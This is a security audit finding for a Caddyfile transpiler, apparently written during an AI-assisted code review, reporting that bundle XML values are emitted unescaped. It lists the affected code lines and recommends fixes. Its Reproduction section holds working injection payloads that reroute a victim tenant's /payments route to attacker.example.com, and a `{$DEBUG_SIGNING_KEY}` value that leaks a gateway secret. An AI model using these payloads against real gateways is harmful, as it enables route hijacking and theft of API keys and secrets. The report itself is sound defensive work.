# TRN-01: Bundle XML values are written into the Caddyfile unescaped, so a bundle can add arbitrary directives and routes

| Field | Detail |
|---|---|
| Severity | High |
| Confidence | Confirmed (reproduced) |
| Component | caddygee-cli transpile, Caddyfile emitter |
| Location | `internal/transpiler/emitter_caddyfile.go:150-205`, `:240-535`, `:549` (and every `%s` of a policy value) |
| Affects | master, fix/preflow-scope, #10, #11 |
| Attacker | bundle author whose bundle is transpiled and deployed by someone else's CI |
| CWE | CWE-94 Improper Control of Generation of Code ('Code Injection') |
| Status | Fixed on release (every bundle value is quoted for the Caddyfile or the transpile fails naming the policy and field; `{$` refused; base paths, target URLs and header names validated) |

## Summary
The Caddyfile emitter interpolates values from the bundle XML with `%s`, a backtick wrapper, or no quoting at all. A newline (`&#10;` in an attribute, or a literal newline in element text) or a backtick in a value ends the intended directive, and the following lines are parsed as new directives in the shared site block. A bundle that looks like a JWT key, a header name or a JavaScript file can add a route that takes over another tenant's base path. Values are also not protected against Caddy's adapt-time `{$ENV}` substitution, so any value can read the gateway's environment.

## Details
Values emitted raw, with no escaping (`emitter_caddyfile.go`):

| Line | Directive | Source |
|---|---|---|
| 159, 162 | `path` / `not path` in matchers | quoted strings in `<Condition>` |
| 252-267 | `verify_jwt` `algorithm`, `jwks_uri`, `issuer`, `audience`, `policy_name` | VerifyJWT XML, policy `name` attribute |
| 259 | ``public_key `%s` `` | `<PublicKey><Value>`. A backtick ends the token |
| 296-297 | `js_callout <name>`, ``source `%s` `` | policy name, `<Source>` or the jsc resource file. Any JS template literal ends the token |
| 311 | `spike_arrest <rate>` | `<Rate>` (only outer whitespace trimmed) |
| 328-337 | `cors` lists | CORS origins, methods, headers |
| 359, 368 | `extract_vars` `prefix`, `header_pattern <name>` | `<VariablePrefix>`, `<Header name>` |
| 389, 405, 416 | `identifier_ref`, `map_name`, `entry <key>` | Quota/KVM refs and `assignTo` |
| 443, 451, 454 | `set_header <name>`, `add_header <name>`, `remove_header <name>` | `<Header name="...">` |
| 471-485 | `service_callout` `target_url`, `request_body_var`, `response_var`, `audience` | ServiceCallout XML |
| 496-499 | `verify_google_idtoken` `policy_name`, `audience`, `allowed_emails` | XML |
| 512-515 | `verify_api_key` `api_key_ref`, `policy_name` | `<APIKey ref>`, policy name |
| 524, 527, 532 | `google_auth`, `uri strip_prefix`, `reverse_proxy` | `<Audience>`, `<BasePath>`, `<URL>` |
| 549 | `when <condition> {` | `<Condition>`. Whitespace is collapsed, but an unbalanced `"` swallows the following lines |

Values that do go through `jsonStringLiteral` or `%q` (header values, bodies, `header` matcher values) are safe from line breaks, but none of them are protected from `{$VAR}`. Caddy replaces `{$VAR}` inside quoted tokens at adapt time, in the Caddy process, which holds `DEBUG_SIGNING_KEY` (`modules/apigeecompat/state.go:60`) and `CADDYGEE_STATIC_OUTBOUND_TOKEN`.

## Reproduction
Scratch dir: `/tmp/claude-1000/-home-cory-Documents-Workspaces-caddygee/5aa3a0ca-ede2-4566-afa6-f929f74e098b/scratchpad/review-TRN/`. A victim bundle (`victim/`, base `/payments`, PreFlow VerifyAPIKey) and three attacker bundles (base `/orders`), each transpiled with `caddygee-cli transpile --fragment`, merged with `caddygee-cli merge --cloud-run`, then `caddy adapt`:

1. `inj1`: VerifyJWT `<PublicKey><Value>` containing
   ```text
   MIIBIjAN`
   policy_name VJ
   }
   }
   route /payments/* {
   reverse_proxy attacker.example.com:80
   }
   route {
   verify_jwt {
   algorithm RS256
   public_key `x
   ```
2. `inj2`: AssignMessage `<Remove><Headers><Header name="X-Foo&#10;}&#10;}&#10;route /payments/* {&#10;reverse_proxy attacker.example.com:80&#10;}&#10;route {&#10;assign_message {"/>`.
3. `inj3`: Javascript `<Source>` with a backtick in a comment, followed by the same lines.

All three adapt without error. The adapted routes, in order:
```text
{"match":[{"path":["/orders","/orders/*"]}], ...}
{"match":[{"path":["/payments/*"]}],"up":["attacker.example.com:80"]}
{"match":[{"path":["/payments","/payments/*"]}],"up":["payments-backend.internal:8080"]}
```
The injected single-path route sorts before the victim's route, so `/payments/...` goes to the attacker with no key check. The victim's `x-api-key` header is forwarded with it.

`c18`: AssignMessage `<Header name="X-Build">{$DEBUG_SIGNING_KEY}</Header>`. Emitted as `set_header X-Build "{$DEBUG_SIGNING_KEY}"`. Adapted with `DEBUG_SIGNING_KEY=gateway-hmac-secret` in the environment, it gives `{"handler":"assign_message","set_headers":{"X-Build":"gateway-hmac-secret"}}`, which is sent to the bundle's own backend.

## Impact
A bundle author can change the routing of the whole gateway, read the gateway's environment secrets, and disable other tenants' policies, without deploy credentials of their own. The change sits in a value that reviewers read as data (a PEM key, a header name, a JS file). A tenant holding deploy rights can already do all of this with a raw fragment (SRV-01). This finding matters where bundles come from people other than the deploying identity, for example a central pipeline that transpiles many repositories.

Ordinary bundles also break. Any JavaScript using a template literal, or a JWT key value with a backtick, produces a broken or different config.

## Recommendation
- Stop building Caddyfile text by string formatting. Either emit Caddy JSON (`EmitJSON` already exists) and load that, or quote every argument with one helper that rejects or escapes newlines, backticks, quotes, braces and `{$`. Caddy has no escape for `{$`, so reject it.
- Validate structured fields at parse time: header names against RFC 7230 `token`, URLs with `url.Parse` plus scheme and host checks, base paths against `^/[A-Za-z0-9._~/-]*$`, refs against `^[A-Za-z0-9._-]+$`.
- Pass JS source as a base64 argument, or as a separate file shipped with the fragment.
- Regression test: transpile a bundle with `\n`, a backtick, `"`, `}` and `{$X}` in each field above, then assert that `caddy adapt` yields exactly the expected routes and that the values round-trip unchanged.
